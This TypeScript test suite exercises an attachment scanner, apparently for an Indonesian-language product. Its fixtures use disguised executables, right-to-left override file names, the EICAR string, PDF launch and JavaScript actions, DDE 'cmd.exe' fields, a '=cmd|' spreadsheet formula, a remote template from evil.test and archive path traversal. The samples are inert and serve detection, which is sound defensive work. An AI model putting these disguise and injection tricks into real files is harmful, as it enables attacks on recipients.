import { describe, expect, test } from "bun:test";
import type { TScanReason } from "@palaloe/contracts";
import { scan, scanBeginning } from "$pkg/scan";
import { scanApart } from "$pkg/scan/apart";
import {
  EXE,
  gz,
  JPG,
  latin,
  note,
  OLE,
  office,
  oldRar,
  PDF,
  packaged,
  packedPdf,
  rar,
  rels,
  tar,
  wide,
  zip,
} from "../made-files";

const VHD = Buffer.alloc(4096);
VHD.write("conectix", VHD.length - 512, "latin1");
const ISO = Buffer.alloc(0x9000);
ISO.write("CD001", 0x8001, "latin1");
const APK = zip([
  { name: "AndroidManifest.xml", data: "\x03\x00\x08\x00" },
  { name: "classes.dex", data: "dex\n035" },
]);
const verdict = (file: Uint8Array, name: string, mimeType?: string) => {
  const { verdict, reason, detail } = scan(file, { name, mimeType });
  return [verdict, reason, detail].filter(Boolean).join(" ");
};

describe("what is never handed out", () => {
  test.each<[string, Buffer, string, string?]>([
    ["Undangan Pernikahan.apk", APK, "program"],
    // The same one, renamed.
    ["Undangan Pernikahan.pdf", APK, "posing"],
    [
      "Resi.zip",
      zip([{ name: "resi/Resi JNE.apk", data: APK }]),
      "inside Resi JNE.apk",
    ],
    ["Invoice.pdf.exe", EXE, "posing"],
    ["Invoice.pdf            .exe ", EXE, "posing"],
    ["Surat Kuasa.pdf", EXE, "posing"],
    ["photo\u202Egpj.exe", EXE, "posing"],
    ["setup.msi", OLE, "program"],
    [
      "Penawaran.doc",
      Buffer.concat([
        OLE,
        Buffer.from("84100c0000000000c000000000000046", "hex"),
      ]),
      "posing",
    ],
    ["scan.jpg", ISO, "disk"],
    [
      "PDF_1847.zip",
      zip([{ name: "PDF_1847.vhd", data: VHD, isDeflated: true }]),
      "inside PDF_1847.vhd",
    ],
    // Its name says nothing, its first bytes do.
    [
      "foto.zip",
      zip([{ name: "IMG_001.jpg", data: EXE, isDeflated: true }]),
      "inside IMG_001.jpg",
    ],
    [
      "a.zip",
      zip([
        { name: "b.zip", data: zip([{ name: "c.scr" }]), isDeflated: true },
      ]),
      "inside c.scr",
    ],
    // Locked, and its name is still there to read.
    [
      "locked.zip",
      zip([{ name: "tool.exe", isLocked: true }]),
      "inside tool.exe",
    ],
    ["contract.pdf", zip([{ name: "setup.bat" }]), "inside setup.bat"],
    [
      "sfx.zip",
      zip([{ name: "run.cmd" }], Buffer.from("something before it")),
      "inside run.cmd",
    ],
    // A picture, and a zip for whoever opens it as one.
    ["promo.jpg", zip([{ name: "promo.exe" }], JPG), "inside promo.exe"],
    [
      "Order.docx",
      office({ name: "word/embeddings/a.bin", data: EXE }),
      "inside a.bin",
    ],
    [
      "Tagihan.pdf",
      latin("%PDF-1.7 /EmbeddedFile /UF (Tagihan.exe) %%EOF"),
      "inside Tagihan.exe",
    ],
    ["bomb.zip", zip([{ name: "0.txt", size: 3_000_000_000 }]), "bomb"],
    [
      "test.txt",
      latin(
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" +
          "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
      ),
      "test",
    ],
    ["file", latin("\x7fELF", 100), "program"],
    ["blob", latin("hello"), "program", "application/x-msdownload"],
  ])("%s", (name, file, reason, ...[mimeType]) => {
    expect(verdict(file, name, mimeType)).toBe(`dangerous ${reason}`);
  });
});

describe("what asks first", () => {
  test.each<[string, Buffer, TScanReason | string]>([
    [
      "statement.zip",
      zip([{ name: "statement.pdf", data: PDF, isLocked: true }]),
      "locked statement.pdf",
    ],
    [
      "gaji.xlsx",
      Buffer.concat([OLE, Buffer.from("EncryptedPackage", "utf16le")]),
      "locked",
    ],
    ["files.rar", latin("Rar!\x1a\x07\x01\x00", 50), "closed"],
    ["broken.zip", latin("PK\x03\x04 garbage"), "closed"],
    [
      "in.zip",
      zip([{ name: "x.7z", data: latin("7z\xbc\xaf\x27\x1c", 20) }]),
      "closed x.7z",
    ],
    ["Rekap.xlsm", office(), "macros"],
    ["Proposal.docx", office({ name: "word/vbaProject.bin" }), "macros"],
    [
      "rekap.xls",
      Buffer.concat([OLE, Buffer.from("_VBA_PROJECT", "utf16le")]),
      "macros",
    ],
    [
      "CV.docx",
      office({
        name: "word/_rels/settings.xml.rels",
        data: rels("attachedTemplate", "http://evil.test/t.dotm"),
        isDeflated: true,
      }),
      "remote",
    ],
    [
      "form.pdf",
      latin("%PDF-1.7 /OpenAction << /S /JavaScript /JS (app.alert) >>"),
      "action",
    ],
    ["go.pdf", latin("%PDF-1.7 << /S /Launch /F (cmd) >>"), "action"],
    ["note.rtf", latin("{\\rtf1 {\\object\\objdata 0105}}"), "action"],
    ["pay.html", latin("<html><script>location='//x'</script>"), "script"],
    ["logo.svg", latin("<svg onload='x()'/>"), "script"],
    ["invoice.pdf", zip([{ name: "a.txt" }]), "mismatch"],
    // It says it is small, and unpacks to more.
    [
      "liar.zip",
      zip([
        {
          name: "b.zip",
          data: zip([{ name: "a.txt", data: "x".repeat(5000) }]),
          isDeflated: true,
          size: 10,
        },
      ]),
      "closed b.zip",
    ],
  ])("%s", (name, file, reason) => {
    expect(verdict(file, name)).toBe(`suspect ${reason}`);
  });
});

describe("what is nothing to worry about", () => {
  test.each<[string, Buffer, string?]>([
    ["Laporan Q3.pdf", PDF, "application/pdf"],
    ["Kontrak.docx", office()],
    // A link in a document is no template.
    [
      "Brosur.docx",
      office({
        name: "word/_rels/document.xml.rels",
        data: '<Relationship Type="http://x/hyperlink" Target="https://shop.test" TargetMode="External"/>',
      }),
    ],
    ["Formulir.pdf", latin("%PDF-1.7 /AcroForm /JS (AFSimple_Calculate)")],
    ["Factur-X.pdf", latin("%PDF-1.7 /EmbeddedFile /UF (factur-x.xml)")],
    ["foto.png", JPG, "image/png"],
    ["IMG-20261227.heic", JPG, "image/heic"],
    [
      "katalog.zip",
      zip([
        { name: "foto/" },
        { name: "foto/1.jpg", data: JPG },
        { name: "harga.docx", data: office(), isDeflated: true },
        { name: "harga.pdf", data: PDF, isDeflated: true },
      ]),
    ],
    ["alamat.txt", latin("Jl. Mawar no. 5")],
    ["catatan.txt", latin("#!/bin/sh\necho halo")],
    ["data.csv", latin("a,b\n1,2\n")],
    ["surat.doc", OLE],
    ["halaman.html", latin("<html><p>Halo</p></html>")],
    ["whatsapp-media", latin("\x00\x00\x00\x18ftypmp42", 100), "video/mp4"],
    ["kosong.pdf", Buffer.alloc(0)],
    ["Toko.Baju", JPG],
  ])("%s", (name, file, ...[mimeType]) => {
    expect(verdict(file, name, mimeType)).toBe("clean");
  });

  test("a large one is quick", () => {
    const big = Buffer.concat([PDF, Buffer.alloc(40 * 1024 * 1024, 0x20)]);
    const started = performance.now();
    expect(verdict(big, "katalog.pdf")).toBe("clean");
    expect(performance.now() - started).toBeLessThan(3_000);
  });
});

test("of one too large to hold, the beginning still tells", () => {
  expect(scanBeginning(EXE, "film.mkv").verdict).toBe("dangerous");
  expect(scanBeginning(PDF, "katalog.pdf")).toEqual({
    verdict: "suspect",
    reason: "large",
  });
});

/** The names of what is in it, however it is wrapped. */
describe("where it is hidden", () => {
  const OLD_MACROS = Buffer.concat([OLE, wide("_VBA_PROJECT")]);
  const many = (count: number) =>
    Array.from({ length: count }, (_, i) => ({ name: `${i}.txt` }));
  test.each<[string, string, Buffer, string]>([
    [
      "macros in a zip",
      "tagihan.zip",
      zip([{ name: "tagihan.xls", data: OLD_MACROS }]),
      "suspect macros tagihan.xls",
    ],
    [
      "a PDF that starts something, in a zip",
      "po.zip",
      zip([{ name: "po.pdf", data: "%PDF-1.7 << /S /Launch /F (cmd) >>" }]),
      "suspect action po.pdf",
    ],
    [
      "a page with a script, in a zip",
      "inv.zip",
      zip([{ name: "inv.html", data: "<script>location='//x'</script>" }]),
      "suspect script inv.html",
    ],
    [
      "a zip that says it is a document",
      "foto.zip",
      zip([
        { name: "[Content_Types].xml" },
        { name: "b.zip", data: zip([{ name: "c.exe", data: EXE }]) },
      ]),
      "dangerous inside c.exe",
    ],
    [
      "two zips, one behind the other",
      "dok.zip",
      Buffer.concat([
        zip([{ name: "tagihan.exe", data: EXE }]),
        zip([{ name: "baca.txt" }]),
      ]),
      "dangerous inside tagihan.exe",
    ],
    [
      "a zip that counts one and holds two",
      "dok.zip",
      zip([{ name: "baca.txt" }, { name: "x.exe" }], undefined, 1),
      "dangerous inside x.exe",
    ],
    [
      "another name in the list than on the file",
      "dok.zip",
      zip([{ name: "baca.txt", localName: "baca.exe" }]),
      "suspect two",
    ],
    [
      "more files than are looked at",
      "dok.zip",
      zip(many(500)),
      "suspect closed",
    ],
    [
      "a path out of the folder",
      "dok.zip",
      zip([{ name: "../../AppData/x.txt" }]),
      "dangerous climbs x.txt",
    ],
    [
      "a RAR",
      "PO.rar",
      rar("PO_2026.exe", EXE),
      "dangerous inside PO_2026.exe",
    ],
    ["an old RAR", "PO.rar", oldRar("PO.scr", EXE), "dangerous inside PO.scr"],
    [
      "a RAR that writes somewhere else",
      "CV.rar",
      rar("CV.pdf", PDF, ":..\\..\\Startup\\x.lnk"),
      "dangerous climbs",
    ],
    ["a tar", "dok.tar", tar(["dok.exe", EXE]), "dangerous inside dok.exe"],
    [
      "a tar.gz",
      "dok.tar.gz",
      gz(tar(["foto/dok.exe", EXE])),
      "dangerous inside dok.exe",
    ],
    ["a gz", "dok.pdf.gz", gz(EXE), "dangerous inside dok.pdf"],
    [
      "a kind of archive nobody uses",
      "a.ace",
      latin("\0\0\0\0\0\0\0**ACE**", 100),
      "suspect closed",
    ],
    ["OneNote", "Tagihan.one", note(EXE), "dangerous inside"],
    [
      "a script in OneNote",
      "Tagihan.one",
      note(latin("<html><script language=vbscript>")),
      "dangerous inside",
    ],
    [
      "JavaScript spelled another way",
      "a.pdf",
      latin("%PDF-1.7 /OpenAction << /S /J#61vaScript /J#53 (app.x) >>"),
      "suspect action",
    ],
    [
      "JavaScript in a packed part of a PDF",
      "a.pdf",
      packedPdf("<< /OpenAction << /S /JavaScript /JS (app.alert) >> >>"),
      "suspect action",
    ],
    [
      "a program in a packed part of a PDF",
      "a.pdf",
      packedPdf("<< /UF (Tagihan.exe) >>", "<< /Type /EmbeddedFile >>"),
      "dangerous inside Tagihan.exe",
    ],
    [
      "its name in digits",
      "a.pdf",
      latin(
        `%PDF-1.7 /EmbeddedFile /UF <${Buffer.from("Tagihan.exe").toString("hex")}>`
      ),
      "dangerous inside Tagihan.exe",
    ],
    [
      "a PDF that opens an address",
      "a.pdf",
      latin("%PDF-1.7 /OpenAction << /S /URI /URI (https://x.test) >>"),
      "suspect action",
    ],
    [
      "a PDF with nothing but a trap",
      "Tagihan.pdf",
      latin("%PDF-1.7 << /S /URI /URI (https://bca-tarif.com/konfirmasi) >>"),
      "suspect link bca-tarif.com",
    ],
    [
      "a form that asks for a password",
      "login.html",
      latin("<form action='https://x.test'><input type=password></form>"),
      "suspect asks",
    ],
    [
      "a page that sends you on",
      "dok.html",
      latin("<meta http-equiv='refresh' content='0;url=https://x.test'>"),
      "suspect sends",
    ],
    [
      "a page in letters of two bytes",
      "dok.html",
      Buffer.concat([
        Buffer.from([0xff, 0xfe]),
        wide("<script>location='//x'</script>"),
      ]),
      "suspect script",
    ],
    [
      "a zip put together out of letters",
      "dok.html",
      latin(
        `<script>var b=atob('UEsDBBQAAAAIA${"A".repeat(400)}');new Blob([b])</script>`
      ),
      "dangerous inside",
    ],
    [
      "a page called XML",
      "dok.xml",
      latin(
        "<html xmlns='http://www.w3.org/1999/xhtml'><script>x()</script></html>"
      ),
      "suspect script",
    ],
    [
      "a script in digits, in a drawing",
      "dok.svg",
      latin("<svg><a href='java&#115;cript:x()'>Buka</a></svg>"),
      "suspect script",
    ],
    [
      "a field of Word in pieces",
      "a.docx",
      zip([
        { name: "[Content_Types].xml" },
        {
          name: "word/document.xml",
          data: "<w:instrText>DDE</w:instrText><w:instrText>AUTO cmd.exe</w:instrText>",
          isDeflated: true,
        },
      ]),
      "suspect action",
    ],
    [
      "a link of Excel to a program",
      "a.xlsx",
      office({
        name: "xl/externalLinks/externalLink1.xml",
        data: '<ddeLink ddeService="cmd"/>',
      }),
      "suspect action",
    ],
    [
      "macros from before there were macros",
      "a.xls",
      Buffer.concat([
        OLE,
        Buffer.from("85000e00000000000001060041424344", "hex"),
      ]),
      "suspect macros",
    ],
    [
      "a program in a document",
      "a.docx",
      office({
        name: "word/embeddings/oleObject1.bin",
        data: packaged("Tagihan.exe"),
        isDeflated: true,
      }),
      "dangerous inside Tagihan.exe",
    ],
    [
      "a picture from a server of Windows",
      "a.docx",
      office({
        name: "word/_rels/document.xml.rels",
        data: rels("image", "file://\\\\1.2.3.4\\s\\a.png"),
      }),
      "suspect remote",
    ],
    [
      "the formulas that are attacked",
      "a.rtf",
      latin(
        "{\\rtf1{\\object\\objemb\\objupdate{\\*\\objdata 01050000020000000b0000004571756174696f6e2e3300}}}"
      ),
      "dangerous exploit",
    ],
    [
      "a template from elsewhere",
      "a.rtf",
      latin("{\\rtf1{\\*\\template http://x.test/t.dotm}}"),
      "suspect remote",
    ],
    [
      "macros of LibreOffice",
      "a.odt",
      zip([
        {
          name: "mimetype",
          data: "application/vnd.oasis.opendocument.text",
        },
        { name: "Basic/Standard/Module1.xml", data: "<script:module/>" },
      ]),
      "suspect macros",
    ],
    [
      "a program on a mail",
      "pesan.eml",
      latin('Subject: x\r\nContent-Type: a/b; name="Tagihan.exe"\r\n\r\nTVqQ'),
      "dangerous inside Tagihan.exe",
    ],
    [
      "a program on a mail of Outlook",
      "pesan.msg",
      Buffer.concat([OLE, wide("sari@shop.com\0Tagihan.exe\0")]),
      "dangerous inside Tagihan.exe",
    ],
    [
      "a command in a sheet",
      "a.csv",
      latin("nama,harga\n=cmd|'/c calc'!A0,1\n"),
      "suspect action",
    ],
    [
      "an app of Windows",
      "a.zip",
      zip([{ name: "AppxManifest.xml", data: "<Package/>" }]),
      "dangerous posing",
    ],
    ["a help file", "a.doc", latin("ITSF\x03", 100), "dangerous posing"],
  ])("%s", (_what, name, file, found) => {
    expect(verdict(file, name)).toBe(found);
  });

  test.each(
    "scf msc msu diagcab website theme pyw pyz ahk mobileconfig ipa desktop rdp hta".split(
      " "
    )
  )("a .%s is a program", (ending) => {
    expect(verdict(latin("x"), `Tagihan.${ending}`)).toBe("dangerous program");
  });
  test.each("py iqy slk mdb webloc mht".split(" "))(
    "a .%s is odd",
    (ending) => {
      expect(verdict(latin("x"), `Tagihan.${ending}`)).toBe("suspect unusual");
    }
  );
});

describe("what looks like one of those and is none", () => {
  test.each<[string, string, Buffer]>([
    [
      "a chart of Excel in Word",
      "a.docx",
      office({
        name: "word/embeddings/Microsoft_Excel_Sheet1.xlsx",
        data: zip([
          { name: "[Content_Types].xml" },
          { name: "xl/workbook.xml" },
        ]),
      }),
    ],
    [
      "a PDF put into Word",
      "a.docx",
      office({
        name: "word/embeddings/oleObject1.bin",
        data: packaged("Brosur.pdf"),
        isDeflated: true,
      }),
    ],
    [
      "a table of contents",
      "a.docx",
      zip([
        { name: "[Content_Types].xml" },
        {
          name: "word/document.xml",
          data: "<w:instrText> TOC </w:instrText><w:t>Alamat DDE</w:t>",
        },
      ]),
    ],
    [
      "a sheet that is a page",
      "rekap.xls",
      latin("<html><table><tr><td>1</td></tr></table></html>"),
    ],
    [
      "a PDF with a link of the shop",
      "a.pdf",
      latin(
        "%PDF-1.7 << /S /URI /URI (https://www.tokopedia.com/kopi) >> /OpenAction [3 0 R /Fit]"
      ),
    ],
    ["a packed PDF", "a.pdf", packedPdf("<< /Type /Catalog /Pages 2 0 R >>")],
    [
      "a form that adds up",
      "a.pdf",
      latin(
        '%PDF-1.7 /AA << /K << /S /JavaScript /JS (AFNumber_Format\\(2, 0, 0, 0, "", true\\);) >> >>'
      ),
    ],
    ["photos in a tar.gz", "foto.tar.gz", gz(tar(["1.jpg", JPG]))],
    [
      "an invoice for the tax office",
      "fk.xml",
      latin(
        "<?xml version='1.0'?><TaxInvoiceBulk><TIN>0</TIN></TaxInvoiceBulk>"
      ),
    ],
    [
      "sums and phone numbers",
      "a.csv",
      latin("a,-5\nb,=SUM(A1:A2)\n+62812,x\n"),
    ],
    [
      "a drawing",
      "d.svg",
      latin(
        "<svg xmlns='http://www.w3.org/2000/svg'><foreignObject><div>Teks</div></foreignObject></svg>"
      ),
    ],
    [
      "a mail with a PDF",
      "p.eml",
      latin(
        'Subject: x\r\nContent-Type: a/b; filename="Tagihan.pdf"\r\n\r\nJV'
      ),
    ],
    // Named after the shop it is for.
    ["a name that ends in .com", "Penawaran toko.com", PDF],
  ])("%s", (_what, name, file) => {
    expect(verdict(file, name)).toBe("clean");
  });

  test("photos in a RAR are only out of sight", () => {
    expect(verdict(rar("foto/1.jpg", JPG), "foto.rar")).toBe("suspect closed");
  });
});

/** Files that are made to keep a scanner busy. */
describe("none of them takes long", () => {
  const spaces = zip(
    Array.from({ length: 5 }, (_, i) => ({
      name: `${" ".repeat(65_000)}x${i}`,
    }))
  );
  const mb = (text: string, count = 8) =>
    text.repeat(Math.ceil((count * 1024 * 1024) / text.length));
  test.each<[string, string, Buffer]>([
    [
      "names of nothing but spaces",
      "foto.zip",
      zip([{ name: "b.zip", data: spaces, isDeflated: true }]),
    ],
    [
      "strings that never end",
      "a.pdf",
      latin(`%PDF-1.7 /EmbeddedFile ${mb("/UF (")}`),
    ],
    ["scripts that never end", "a.pdf", latin(`%PDF-1.7 /AA ${mb("/JS (AF")}`)],
    ["parts that are none", "a.pdf", latin(`%PDF-1.7 ${mb("/ObjStm ")}`)],
    ["tags that never end", "a.html", latin(mb("<input "))],
    ["digits that never end", "a.html", latin(mb("&#1"))],
    ["links that never end", "a.html", latin(mb("href='https:"))],
    [
      "groups that never end",
      "a.rtf",
      latin(`{\\rtf1${mb("{\\*\\template ")}`),
    ],
    ["fields that never end", "a.rtf", latin(`{\\rtf1${mb("\\fldinst{")}`)],
    ["cells that never end", "a.csv", latin(mb("=cmd "))],
    ["names that never end", "a.eml", latin(mb("name="))],
    ["dots and letters", "a.msg", Buffer.concat([OLE, wide(mb(".a", 4))])],
    [
      "sheets that are none",
      "a.xls",
      Buffer.concat([OLE, Buffer.alloc(8 << 20, "85001000", "hex")]),
    ],
  ])("%s", (_what, name, file) => {
    const started = performance.now();
    verdict(file, name);
    expect(performance.now() - started).toBeLessThan(2_500);
  });
});

test("in a process of its own it says the same", async () => {
  const about = { name: "Undangan.pdf", mimeType: null, isAll: true };
  expect(await scanApart(APK, about)).toEqual({
    verdict: "dangerous",
    reason: "posing",
  });
  expect(await scanApart(PDF, { ...about, isAll: false })).toEqual({
    verdict: "suspect",
    reason: "large",
  });
});

test("a name says what it is with marks in it that nobody sees", () => {
  const code = Buffer.from("new ActiveXObject('WScript.Shell').Run('calc')");
  const plain = scan(code, { name: "Invoice.js" });
  expect(plain.verdict).not.toBe("clean");
  for (const name of [
    "Invoice.js\u200b",
    "Invoice.js\u0001",
    "Invoice.j\u0001s",
    "Invoice.js\u00ad",
    "Invoice.js\u3164",
    "Invoice.js\ufe0f",
    "Invoice.js/",
    "Invoice.\u2060js. ",
  ]) {
    expect(scan(code, { name })).toEqual(plain);
  }
});
